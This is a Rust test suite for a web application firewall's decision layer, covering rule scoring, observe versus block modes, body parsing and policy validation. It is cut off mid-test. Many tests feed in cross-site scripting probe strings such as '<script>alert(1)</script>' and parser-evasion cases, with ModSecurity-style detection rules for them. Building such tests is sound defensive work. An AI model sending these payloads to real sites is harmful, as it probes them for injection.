//! The decision layer: one verdict per request, with its reasons, and the
//! same reasons whether the policy observes or blocks.

use mxwaf_engine::{
    Action, Cause, Deadline, Layer, Mode, Policy, RawScan, ReadFailure, Request, RuleSet, Semantic,
    SemanticExclusion, SourceFile, TargetExclusion, TruncatedBody, UnparsedBody, Waf,
};

const RULES: &str = "\
SecAction \"id:1,phase:1,pass,nolog,setvar:tx.score=0\"\n\
SecRule ARGS \"@contains <script\" \"id:10,phase:2,pass,t:none,t:lowercase,msg:'XSS in %{MATCHED_VAR_NAME}',severity:CRITICAL,tag:'attack-xss',tag:'paranoia-level/1',setvar:tx.score=+5\"\n\
SecRule REQUEST_HEADERS:User-Agent \"@pm nikto\" \"id:11,phase:1,pass,t:none,msg:'Scanner',severity:WARNING,tag:'attack-reputation-scanner',setvar:tx.score=+2\"\n\
SecRule TX:score \"@ge 5\" \"id:99,phase:2,deny,status:403,msg:'Score %{tx.score}'\"\n\
SecRule ARGS \"@contains never-reached\" \"id:100,phase:2,pass,t:none,msg:'After the deny'\"\n";

fn waf() -> Waf {
    let sources = [SourceFile {
        name: "test.conf",
        text: RULES,
    }];
    Waf::new(RuleSet::compile(&sources, &[]).expect("rules load"))
}

fn get(uri: &str) -> Request {
    Request {
        method: b"GET".to_vec(),
        uri: uri.as_bytes().to_vec(),
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![(b"Host".to_vec(), b"example.com".to_vec())],
        ..Request::default()
    }
}

/// Blocking, with the semantic layer off: most tests here are about rules
/// and parsers, and pin the exact signals those produce. Refusing what cannot
/// be judged, as a sensitive route is configured to.
fn block() -> Policy {
    Policy {
        mode: Mode::Block,
        semantic: Semantic::Off,
        unparsed_body: UnparsedBody::Block,
        truncated_body: TruncatedBody::Block,
        malformed_body: ReadFailure::Block,
        ambiguous_content_type: ReadFailure::Block,
        too_many_arguments: ReadFailure::Block,
        raw_scan: RawScan::Off,
        ..Policy::default()
    }
}

#[test]
fn a_request_past_its_deadline_is_let_through_and_recorded() {
    use std::time::Duration;
    // The semantic layer is where the deadline is checked; a query value gives
    // it something to look at.
    let policy = Policy {
        semantic: Semantic::Block,
        ..block()
    };
    let request = get("/?q=hello");

    // No deadline: the ordinary path, nothing recorded as an overrun.
    let within = waf().inspect(&request, &policy);
    assert_eq!(within.action, Action::Allow);
    assert!(!within.signals.iter().any(|s| s.id == "budget-exhausted"));

    // A deadline already reached: the detection layers are skipped, the
    // request is let through, and the overrun is recorded once.
    let past = waf()
        .begin_within(&request, &policy, Deadline::after(Duration::ZERO))
        .request()
        .0;
    assert_eq!(past.action, Action::Allow);
    assert_eq!(
        past.signals
            .iter()
            .filter(|s| s.id == "budget-exhausted")
            .count(),
        1
    );
}

#[test]
fn a_new_policy_observes() {
    assert_eq!(Policy::default().mode, Mode::Observe);
    // What cannot be judged passes, reported, unless a route says otherwise.
    assert_eq!(Policy::default().unparsed_body, UnparsedBody::Record);
    assert_eq!(
        Policy::default().truncated_body,
        TruncatedBody::InspectPrefix
    );
}

#[test]
fn block_mode_blocks_and_names_the_cause() {
    let decision = waf().inspect(&get("/?q=<SCRIPT>"), &block());
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert_eq!(decision.verdict, decision.action);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 99 }));

    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["10", "99"]);
    let xss = &decision.signals[0];
    assert_eq!(xss.layer, Layer::Rules);
    assert_eq!(xss.category.as_deref(), Some("xss"));
    assert_eq!(xss.severity, Some(2));
    assert_eq!(xss.location, "ARGS:q");
    assert_eq!(xss.evidence, b"<script>");
    assert_eq!(xss.message, b"XSS in ARGS:q");
    assert_eq!(decision.signals[1].message, b"Score 5");
    assert_eq!(decision.signals[1].category, None);
}

#[test]
fn a_clean_request_is_allowed_with_no_signals() {
    for policy in [block(), Policy::default()] {
        let decision = waf().inspect(&get("/?q=hello"), &policy);
        assert_eq!(decision.action, Action::Allow);
        assert_eq!(decision.verdict, Action::Allow);
        assert_eq!(decision.cause, None);
        // The set-up rule matched, but it is not an observation.
        assert!(decision.signals.is_empty());
    }
}

#[test]
fn a_finding_below_the_threshold_is_a_signal_and_not_a_block() {
    let mut request = get("/");
    request
        .headers
        .push((b"User-Agent".to_vec(), b"Nikto/2".to_vec()));
    let decision = waf().inspect(&request, &block());
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.cause, None);
    assert_eq!(decision.signals.len(), 1);
    assert_eq!(
        decision.signals[0].category.as_deref(),
        Some("reputation-scanner")
    );
}

#[test]
fn observe_mode_allows_and_records_what_block_mode_would_do() {
    let request = get("/?q=<script>&x=never-reached");
    let observing = Policy {
        semantic: Semantic::Off,
        ..Policy::default()
    };
    let observed = waf().inspect(&request, &observing);
    assert_eq!(observed.action, Action::Allow);
    assert_eq!(observed.verdict, Action::Block { status: 403 });
    assert_eq!(observed.cause, Some(Cause::Rule { rule_id: 99 }));

    // Observing does not stop at the rule that would deny: what comes after
    // it is recorded too, which block mode never gets to evaluate.
    let ids = |signals: &[mxwaf_engine::Signal]| -> Vec<String> {
        signals.iter().map(|s| s.id.clone()).collect()
    };
    assert_eq!(ids(&observed.signals), ["10", "99", "100"]);
    let blocked = waf().inspect(&request, &block());
    assert_eq!(ids(&blocked.signals), ["10", "99"]);
    assert_eq!(blocked.verdict, observed.verdict);
    assert_eq!(blocked.cause, observed.cause);
}

#[test]
fn a_body_that_is_not_parsed_blocks_unless_the_policy_says_otherwise() {
    let mut request = get("/api");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/octet-stream".to_vec(),
    ));
    request.body = b"<q>hello</q>".to_vec();

    let decision = waf().inspect(&request, &block());
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert_eq!(decision.cause, Some(Cause::UnparsedBody));
    assert_eq!(decision.signals.len(), 1);
    assert_eq!(decision.signals[0].layer, Layer::Parser);
    assert_eq!(decision.signals[0].id, "body-not-parsed");

    // Observed: allowed, and the record shows it would have been blocked.
    let observing = Policy {
        mode: Mode::Observe,
        ..block()
    };
    let observed = waf().inspect(&request, &observing);
    assert_eq!(observed.action, Action::Allow);
    assert_eq!(observed.verdict, Action::Block { status: 403 });

    // Relaxed explicitly: the signal stays, the block goes.
    let relaxed = Policy {
        mode: Mode::Block,
        unparsed_body: UnparsedBody::Record,
        ..Policy::default()
    };
    let decision = waf().inspect(&request, &relaxed);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.cause, None);
    assert_eq!(decision.signals.len(), 1);

    // A form body is parsed, so none of this applies.
    request.headers.pop();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded".to_vec(),
    ));
    request.body = b"q=hello".to_vec();
    let decision = waf().inspect(&request, &block());
    assert_eq!(decision.action, Action::Allow);
    assert!(decision.signals.is_empty());
}

#[test]
fn a_rule_set_that_is_switched_off_stays_off() {
    let sources = [SourceFile {
        name: "test.conf",
        text: "SecRuleEngine Off\nSecRule REQUEST_URI \"@contains evil\" \"id:1,phase:1,deny\"\n",
    }];
    let off = Waf::new(RuleSet::compile(&sources, &[]).expect("rules load"));
    let decision = off.inspect(&get("/evil"), &block());
    assert_eq!(decision.action, Action::Allow);
    // Allowed, but not indistinguishable from a request that was inspected.
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["rule-engine-off"]);
    assert!(waf().inspect(&get("/"), &block()).signals.is_empty());
}

#[test]
fn a_request_with_more_arguments_than_are_inspected_is_blocked() {
    let policy = Policy {
        mode: Mode::Block,
        max_arguments: 3,
        too_many_arguments: ReadFailure::Block,
        raw_scan: RawScan::Off,
        ..Policy::default()
    };
    // The payload sits in the fourth argument, which is not inspected; the
    // request is blocked for having it, not waved through.
    let decision = waf().inspect(&get("/?a=1&b=2&c=3&q=<script>"), &policy);
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert_eq!(decision.cause, Some(Cause::TooManyArguments));
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["too-many-arguments"]);

    // At the limit everything is inspected and nothing is flagged.
    let decision = waf().inspect(&get("/?a=1&b=2&q=<script>"), &policy);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 99 }));
    let decision = waf().inspect(&get("/?a=1&b=2&c=3"), &policy);
    assert_eq!(decision.action, Action::Allow);
    assert!(decision.signals.is_empty());

    // Query and body arguments count together.
    let mut request = get("/?a=1&b=2");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded".to_vec(),
    ));
    request.body = b"c=3&d=4".to_vec();
    assert_eq!(
        waf().inspect(&request, &policy).cause,
        Some(Cause::TooManyArguments)
    );
}

#[test]
fn several_content_types_are_refused_as_ambiguous() {
    let mut request = get("/");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"multipart/form-data; boundary=b".to_vec(),
    ));
    request.headers.push((
        b"content-type".to_vec(),
        b"application/x-www-form-urlencoded".to_vec(),
    ));
    request.body = b"q=hello".to_vec();
    let decision = waf().inspect(&request, &block());
    assert_eq!(decision.cause, Some(Cause::MalformedBody));
}

fn json(body: &str) -> Request {
    let mut request = get("/api");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/json; charset=utf-8".to_vec(),
    ));
    request.body = body.as_bytes().to_vec();
    request
}

#[test]
fn json_bodies_are_inspected_value_by_value() {
    let decision = waf().inspect(
        &json(r#"{"profile": {"bio": ["hi", "\u003cSCRIPT\u003e"]}}"#),
        &block(),
    );
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 99 }));
    assert_eq!(decision.signals[0].location, "ARGS:json.profile.bio");
    assert_eq!(decision.signals[0].evidence, b"<script>");

    // A payload hidden behind a repeated key is still seen.
    let decision = waf().inspect(&json(r#"{"q": "<script>", "q": "fine"}"#), &block());
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 99 }));

    let decision = waf().inspect(&json(r#"{"q": "hello", "n": [1, 2, 3]}"#), &block());
    assert_eq!(decision.action, Action::Allow);
    assert!(decision.signals.is_empty());
}

#[test]
fn a_malformed_json_body_is_blocked_not_guessed_at() {
    for body in [
        r#"{"q": "<script>",}"#,
        r#"{"q": "x"} trailing"#,
        "{'q': 'x'}",
        r#"{"q": "x" /* comment */}"#,
    ] {
        let decision = waf().inspect(&json(body), &block());
        assert_eq!(decision.action, Action::Block { status: 403 }, "{body}");
        assert_eq!(decision.cause, Some(Cause::MalformedBody), "{body}");
        assert_eq!(decision.signals[0].id, "body-malformed");

        let observed = waf().inspect(
            &json(body),
            &Policy {
                malformed_body: ReadFailure::Block,
                ..Policy::default()
            },
        );
        assert_eq!(observed.action, Action::Allow);
        assert_eq!(observed.verdict, Action::Block { status: 403 });
    }
}

#[test]
fn only_the_whole_media_type_selects_the_json_parser() {
    let with_type = |content_type: &str| {
        let mut request = json(r#"{"q": "<script>"}"#);
        request.headers.pop();
        request
            .headers
            .push((b"Content-Type".to_vec(), content_type.as_bytes().to_vec()));
        request
    };
    for parsed in [
        "application/json",
        "Application/JSON ; charset=UTF-8",
        "application/vnd.api+json",
    ] {
        let decision = waf().inspect(&with_type(parsed), &block());
        assert_eq!(
            decision.cause,
            Some(Cause::Rule { rule_id: 99 }),
            "{parsed}"
        );
    }
    for unparsed in [
        "application/jsonx",
        "application/json-seq",
        "xapplication/json",
    ] {
        let decision = waf().inspect(&with_type(unparsed), &block());
        assert_eq!(decision.cause, Some(Cause::UnparsedBody), "{unparsed}");
    }
}

#[test]
fn json_values_count_towards_the_argument_limit() {
    let policy = Policy {
        mode: Mode::Block,
        max_arguments: 3,
        too_many_arguments: ReadFailure::Block,
        ..Policy::default()
    };
    let decision = waf().inspect(&json("[1, 2, 3, \"<script>\"]"), &policy);
    assert_eq!(decision.cause, Some(Cause::TooManyArguments));
    let decision = waf().inspect(&json("[1, 2, \"<script>\"]"), &policy);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 99 }));
}

fn waf_with(rules: &str) -> Waf {
    let sources = [SourceFile {
        name: "test.conf",
        text: rules,
    }];
    Waf::new(RuleSet::compile(&sources, &[]).expect("rules load"))
}

#[test]
fn observe_mode_accounts_for_allow_when_it_says_what_block_mode_would_do() {
    let rules = "SecRule REQUEST_HEADERS:X-Trusted \"@streq yes\" \"id:1,phase:1,SCOPE,t:none\"\n\
                 SecRule ARGS \"@contains evil\" \"id:2,phase:1,deny,t:none\"\n\
                 SecRule ARGS \"@contains evil\" \"id:3,phase:2,deny,t:none\"\n";
    let mut trusted = get("/?q=evil");
    trusted
        .headers
        .push((b"X-Trusted".to_vec(), b"yes".to_vec()));
    for (scope, expected) in [
        ("allow", Action::Allow),
        ("allow:request", Action::Allow),
        // The phase is let through; the next phase still blocks.
        ("allow:phase", Action::Block { status: 403 }),
    ] {
        let waf = waf_with(&rules.replace("SCOPE", scope));
        let blocked = waf.inspect(&trusted, &block());
        let observed = waf.inspect(&trusted, &Policy::default());
        assert_eq!(blocked.action, expected, "{scope}");
        assert_eq!(observed.verdict, expected, "{scope}");
        assert_eq!(observed.cause, blocked.cause, "{scope}");
        assert_eq!(observed.action, Action::Allow);
        // Without the header nothing is allowed through.
        let plain = waf.inspect(&get("/?q=evil"), &Policy::default());
        assert_eq!(plain.cause, Some(Cause::Rule { rule_id: 2 }), "{scope}");
    }
}

#[test]
fn detection_only_asked_for_by_the_rules_holds_under_a_blocking_policy() {
    let waf = waf_with(
        "SecRuleEngine DetectionOnly\n\
         SecRule ARGS \"@contains evil\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n",
    );
    let decision = waf.inspect(&get("/?q=evil"), &block());
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.verdict, Action::Block { status: 403 });
    // The blocking policy was held back, and the decision says by what.
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["rules-detection-only", "2"]);
    assert_eq!(
        waf.inspect(&get("/?q=evil"), &Policy::default())
            .signals
            .len(),
        1
    );

    // For one request, by a rule: what is denied afterwards is a finding only.
    let waf = waf_with(
        "SecRule REQUEST_HEADERS:X-Mode \"@streq observe\" \"id:1,phase:1,pass,nolog,t:none,ctl:ruleEngine=DetectionOnly\"\n\
         SecRule ARGS \"@contains evil\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n",
    );
    let mut request = get("/?q=evil");
    assert_eq!(
        waf.inspect(&request, &block()).action,
        Action::Block { status: 403 }
    );
    request
        .headers
        .push((b"X-Mode".to_vec(), b"observe".to_vec()));
    let decision = waf.inspect(&request, &block());
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.verdict, Action::Allow);
    // The match, and that it did not block because a rule said so.
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["detection-only-by-rule", "2"]);
    // Observing, the record says the same: block mode would not have blocked.
    let observed = waf.inspect(&request, &Policy::default());
    let ids: Vec<&str> = observed.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["detection-only-by-rule", "2"]);
}

#[test]
fn a_content_type_with_two_readings_is_refused() {
    let mut request = get("/");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded, multipart/form-data; boundary=b".to_vec(),
    ));
    request.body = b"q=<script>".to_vec();
    // Refused whatever the policy says about unknown formats: which of the
    // two the backend believes is what the sender is counting on.
    let lenient = Policy {
        unparsed_body: UnparsedBody::Record,
        ..block()
    };
    assert_eq!(
        waf().inspect(&request, &lenient).cause,
        Some(Cause::MalformedBody)
    );
    // The same list as a proxy that joins repeated headers would hand it
    // over, and readings that differ in where the type ends.
    for ambiguous in [
        "text/plain;charset=utf-8,application/x-www-form-urlencoded",
        "application/json;charset=UTF-8, application/json",
        "application/json; a=\"\\\",b\"x, text/plain",
    ] {
        request.headers.pop();
        request
            .headers
            .push((b"Content-Type".to_vec(), ambiguous.as_bytes().to_vec()));
        assert_eq!(
            waf().inspect(&request, &lenient).cause,
            Some(Cause::MalformedBody),
            "{ambiguous}"
        );
        // Cut short or not.
        request.body_truncated = true;
        let cut = Policy {
            truncated_body: TruncatedBody::InspectPrefix,
            ..lenient.clone()
        };
        assert_eq!(
            waf().inspect(&request, &cut).cause,
            Some(Cause::MalformedBody),
            "{ambiguous}"
        );
        request.body_truncated = false;
    }
    // One declaration that is merely badly written selects no parser: an
    // unknown format, which the policy decides about.
    for odd in [
        "application/x-www-form-urlencoded x",
        "application/x-www-form-urlencoded\tx",
        "\"application/json\"",
        "application",
        "",
    ] {
        request.headers.pop();
        request
            .headers
            .push((b"Content-Type".to_vec(), odd.as_bytes().to_vec()));
        assert_eq!(
            waf().inspect(&request, &block()).cause,
            Some(Cause::UnparsedBody),
            "{odd}"
        );
        assert_eq!(waf().inspect(&request, &lenient).cause, None, "{odd}");
    }
    // A comma inside a quoted parameter lists nothing, escaped quote or not.
    request.headers.pop();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded; note=\"a\\\",b\"".to_vec(),
    ));
    assert!(matches!(
        waf().inspect(&request, &block()).cause,
        Some(Cause::Rule { .. })
    ));
    request.headers.pop();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded; note=\"a,b\"".to_vec(),
    ));
    // Parsed as a form, so a rule saw the argument.
    assert!(matches!(
        waf().inspect(&request, &block()).cause,
        Some(Cause::Rule { .. })
    ));
    request.headers.pop();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencodedx".to_vec(),
    ));
    assert_eq!(
        waf().inspect(&request, &block()).cause,
        Some(Cause::UnparsedBody)
    );
}

#[test]
fn a_payload_in_the_key_of_an_empty_container_is_seen() {
    let rules = "SecRule ARGS_NAMES \"@contains <script\" \"id:5,phase:2,deny,t:none,msg:'x'\"\n";
    for body in [
        r#"{"<script>alert(1)</script>": {}}"#,
        r#"{"a": {"<script>": []}}"#,
    ] {
        let decision = waf_with(rules).inspect(&json(body), &block());
        assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 5 }), "{body}");
    }
    let decision = waf_with(rules).inspect(&json(r#"{"a": {}, "b": []}"#), &block());
    assert_eq!(decision.action, Action::Allow);
}

#[test]
fn a_json_body_whose_names_outgrow_it_is_blocked() {
    let body = format!("{{\"{}\":[{}1]}}", "k".repeat(50_000), "1,".repeat(500));
    let decision = waf().inspect(&json(&body), &block());
    assert_eq!(decision.cause, Some(Cause::TooManyArguments));
}

#[test]
fn a_policy_sets_variables_before_the_first_rule_runs() {
    // The rule set fills in a default only where the policy has not set one,
    // which is how the Core Rule Set reads its thresholds.
    let waf = waf_with(
        "SecRule &TX:threshold \"@eq 0\" \"id:1,phase:1,pass,nolog,setvar:tx.threshold=5\"\n\
         SecRule ARGS \"@contains bad\" \"id:2,phase:2,pass,t:none,msg:'x',setvar:tx.score=+5\"\n\
         SecRule TX:score \"@ge %{tx.threshold}\" \"id:9,phase:2,deny,msg:'x'\"\n",
    );
    let lenient = Policy {
        mode: Mode::Block,
        // Names are matched without regard to case, like every TX name.
        variables: vec![("Threshold".to_string(), b"10".to_vec())],
        ..Policy::default()
    };
    let one = get("/?a=bad");
    let two = get("/?a=bad&b=bad");
    assert_eq!(
        waf.inspect(&one, &block()).cause,
        Some(Cause::Rule { rule_id: 9 })
    );
    assert_eq!(waf.inspect(&one, &lenient).action, Action::Allow);
    assert_eq!(waf.inspect(&one, &lenient).signals.len(), 1);
    assert_eq!(
        waf.inspect(&two, &lenient).cause,
        Some(Cause::Rule { rule_id: 9 })
    );
    // One policy's variables do not leak into the next request.
    assert_eq!(
        waf.inspect(&one, &block()).cause,
        Some(Cause::Rule { rule_id: 9 })
    );
}

#[test]
fn a_policy_excludes_rules_for_its_route_only() {
    let excluding = Policy {
        mode: Mode::Block,
        excluded_rules: vec![(10, 10), (500, 599)],
        ..block()
    };
    let request = get("/?q=<script>");
    let decision = waf().inspect(&request, &excluding);
    assert_eq!(decision.action, Action::Allow);
    assert!(decision.signals.is_empty());
    assert_eq!(
        waf().inspect(&request, &block()).cause,
        Some(Cause::Rule { rule_id: 99 })
    );
    // Other rules still run under the excluding policy.
    let mut scanner = get("/?q=<script>");
    scanner
        .headers
        .push((b"User-Agent".to_vec(), b"nikto".to_vec()));
    assert_eq!(waf().inspect(&scanner, &excluding).signals.len(), 1);
}

#[test]
fn a_body_that_was_cut_off_blocks_unless_the_policy_inspects_the_prefix() {
    let mut request = get("/");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded".to_vec(),
    ));
    request.body = b"q=hello&rest=".to_vec();
    request.body_truncated = true;

    let decision = waf().inspect(&request, &block());
    assert_eq!(decision.cause, Some(Cause::TruncatedBody));
    assert_eq!(decision.signals[0].id, "body-truncated");

    let prefix = Policy {
        mode: Mode::Block,
        truncated_body: TruncatedBody::InspectPrefix,
        ..Policy::default()
    };
    let decision = waf().inspect(&request, &prefix);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.signals.len(), 1);
    // The part that is there is still inspected.
    request.body = b"q=<script>&rest=".to_vec();
    assert_eq!(
        waf().inspect(&request, &prefix).cause,
        Some(Cause::Rule { rule_id: 99 })
    );

    request.body_truncated = false;
    request.body = b"q=hello".to_vec();
    assert!(waf().inspect(&request, &block()).signals.is_empty());
}

#[test]
fn the_response_is_inspected_with_what_the_request_left_behind() {
    use mxwaf_engine::Response;
    let (blocking, observing) = (block(), Policy::default());
    let waf = waf_with(
        "SecRule ARGS:debug \"@streq 1\" \"id:1,phase:2,pass,nolog,t:none,setvar:tx.debug=1\"\n\
         SecRule RESPONSE_STATUS \"@rx ^5\" \"id:2,phase:3,pass,t:none,msg:'Server error'\"\n\
         SecRule RESPONSE_HEADERS:X-Powered-By \"@contains PHP\" \"id:3,phase:3,pass,t:none,msg:'x'\"\n\
         SecRule RESPONSE_BODY \"@contains SQL syntax\" \"id:4,phase:4,deny,status:502,t:none,msg:'Leak',chain\"\n\
         \x20   SecRule &TX:debug \"@eq 0\" \"t:none\"\n\
         SecRule RESPONSE_BODY \"@contains SQL syntax\" \"id:5,phase:5,pass,t:none,msg:'Logged'\"\n",
    );
    let response = |status: u16, body: &str| Response {
        status,
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![(b"X-Powered-By".to_vec(), b"PHP/8.3".to_vec())],
        body: body.as_bytes().to_vec(),
        body_truncated: false,
    };
    let ids = |decision: &mxwaf_engine::Decision| -> Vec<String> {
        decision.signals.iter().map(|s| s.id.clone()).collect()
    };

    let request = get("/");
    let leak = response(500, "You have an error in your SQL syntax");
    let (first, inspection) = waf.begin(&request, &blocking).request();
    assert_eq!(first.action, Action::Allow);
    let decision = inspection.response(&leak);
    assert_eq!(decision.action, Action::Block { status: 502 });
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 4 }));
    // The logging phase still runs after the response was refused.
    assert_eq!(ids(&decision), ["2", "3", "4", "5"]);

    // A variable set while reading the request changes what the response rule does.
    let debugging = get("/?debug=1");
    let (_, inspection) = waf.begin(&debugging, &blocking).request();
    let decision = inspection.response(&leak);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(ids(&decision), ["2", "3", "5"]);

    // Nothing to report about an ordinary answer, apart from the header.
    let fine = response(200, "hello");
    let (_, inspection) = waf.begin(&request, &blocking).request();
    assert_eq!(ids(&inspection.response(&fine)), ["3"]);

    // Observed, the response is let through and the verdict recorded.
    let (_, inspection) = waf.begin(&request, &observing).request();
    let decision = inspection.response(&leak);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.verdict, Action::Block { status: 502 });
}

#[test]
fn a_request_that_was_blocked_or_allowed_outright_has_no_response_phase() {
    use mxwaf_engine::Response;
    let blocking = block();
    let rules = "SecRule ARGS:a \"@streq deny\" \"id:1,phase:2,deny,t:none,msg:'x'\"\n\
                 SecRule ARGS:a \"@streq allow\" \"id:2,phase:2,allow,t:none,msg:'x'\"\n\
                 SecRule ARGS:a \"@streq request\" \"id:3,phase:2,allow:request,t:none,msg:'x'\"\n\
                 SecRule RESPONSE_STATUS \"@streq 200\" \"id:9,phase:3,pass,t:none,msg:'x'\"\n";
    let waf = waf_with(rules);
    let answer = Response {
        status: 200,
        ..Response::default()
    };
    let response_signals = |uri: &str| {
        let request = get(uri);
        let (_, inspection) = waf.begin(&request, &blocking).request();
        inspection.response(&answer).signals.len()
    };
    assert_eq!(response_signals("/?a=x"), 1);
    assert_eq!(response_signals("/?a=deny"), 0);
    assert_eq!(response_signals("/?a=allow"), 0);
    // `allow:request` ends the request phases only.
    assert_eq!(response_signals("/?a=request"), 1);
}

#[test]
fn the_logging_phase_records_and_cannot_block() {
    use mxwaf_engine::Response;
    let waf = waf_with(
        "SecRule ARGS:a \"@streq deny\" \"id:1,phase:2,deny,t:none,msg:'x'\"\n\
         SecRule REQUEST_URI \"@contains /\" \"id:9,phase:5,deny,t:none,msg:'logged'\"\n",
    );
    let blocking = block();
    let answer = Response {
        status: 200,
        ..Response::default()
    };
    // It runs for a request that is refused, where no response will follow.
    let refused = get("/?a=deny");
    let (decision, _) = waf.begin(&refused, &blocking).request();
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 1 }));
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["1", "9"]);

    // After a response, its `deny` is a record, not a verdict; and it has
    // run once, not twice.
    let fine = get("/?a=x");
    let (first, inspection) = waf.begin(&fine, &blocking).request();
    assert!(first.signals.is_empty());
    let decision = inspection.response(&answer);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.cause, None);
    assert_eq!(decision.signals.len(), 1);
}

#[test]
fn a_policy_that_cannot_be_applied_as_given_blocks_and_says_why() {
    let request = get("/?q=hello");
    for (name, value) in [
        ("tx.blocking_paranoia_level", "2"),
        ("TX:blocking_paranoia_level", "2"),
        ("", "1"),
        ("blocking_paranoia_level", "abc"),
        ("blocking_paranoia_level", ""),
        ("blocking_paranoia_level", "0x4"),
        ("inbound_anomaly_score_threshold", "-5"),
    ] {
        let policy = Policy {
            mode: Mode::Block,
            variables: vec![(name.to_string(), value.as_bytes().to_vec())],
            ..Policy::default()
        };
        let decision = waf().inspect(&request, &policy);
        assert_eq!(decision.cause, Some(Cause::InvalidPolicy), "{name}={value}");
        assert_eq!(decision.signals[0].layer, Layer::Policy);
        assert_eq!(decision.signals[0].id, "policy-invalid");
    }
    let reversed = Policy {
        mode: Mode::Block,
        excluded_rules: vec![(9, 2)],
        ..Policy::default()
    };
    assert_eq!(
        waf().inspect(&request, &reversed).cause,
        Some(Cause::InvalidPolicy)
    );
    // Observed, the request passes and the finding is recorded.
    let observed = Policy {
        variables: vec![("blocking_paranoia_level".to_string(), b"x".to_vec())],
        ..Policy::default()
    };
    let decision = waf().inspect(&request, &observed);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.verdict, Action::Block { status: 403 });
    // Other variables may hold anything.
    let fine = Policy {
        mode: Mode::Block,
        variables: vec![("allowed_methods".to_string(), b"GET HEAD".to_vec())],
        ..Policy::default()
    };
    assert!(waf().inspect(&request, &fine).signals.is_empty());
}

#[test]
fn excluding_a_rule_that_blocks_is_visible() {
    // Rule 99 is the one that turns a score into a block.
    let policy = Policy {
        mode: Mode::Block,
        excluded_rules: vec![(90, 100)],
        ..block()
    };
    let decision = waf().inspect(&get("/?q=<script>"), &policy);
    assert_eq!(decision.action, Action::Allow);
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["blocking-rule-excluded", "10"]);
    assert_eq!(
        decision.signals[0].message,
        b"The policy excludes rules that block: 99"
    );
    // Excluding a detection rule is ordinary and says nothing.
    let policy = Policy {
        mode: Mode::Block,
        excluded_rules: vec![(10, 10)],
        ..Policy::default()
    };
    assert!(waf().inspect(&get("/?q=hello"), &policy).signals.is_empty());
}

#[test]
fn a_structured_body_cut_short_does_not_pass_on_its_bytes() {
    let waf = waf_with(
        "SecRule ARGS \"@contains <script\" \"id:1,phase:2,deny,t:none,msg:'x'\"\n\
         SecRule REQUEST_BODY \"@contains <script\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n",
    );
    let mut request = json("{\"q\": \"<script>\", \"rest\": \"cut off he");
    request.body_truncated = true;
    let prefix = Policy {
        mode: Mode::Block,
        truncated_body: TruncatedBody::InspectPrefix,
        ..Policy::default()
    };
    // The beginning is inspected field by field, and the bytes as well.
    let decision = waf.inspect(&request, &prefix);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 1 }));
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["body-truncated", "1", "semantic-xss"]);
    // The bytes are still offered, where no rule on the fields stops it first.
    let bytes = waf_with(
        "SecRule REQUEST_BODY \"@contains <script\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n",
    );
    assert_eq!(
        bytes.inspect(&request, &prefix).cause,
        Some(Cause::Rule { rule_id: 2 })
    );
    // In the string the cut fell in too.
    let mut inside = json("{\"rest\": \"cut off <script");
    inside.body_truncated = true;
    assert_eq!(
        waf.inspect(&inside, &prefix).cause,
        Some(Cause::Rule { rule_id: 1 })
    );
    let harmless = {
        let mut harmless = json("{\"q\": \"hello\", \"rest\": \"cut off he");
        harmless.body_truncated = true;
        harmless
    };
    let decision = waf.inspect(&harmless, &prefix);
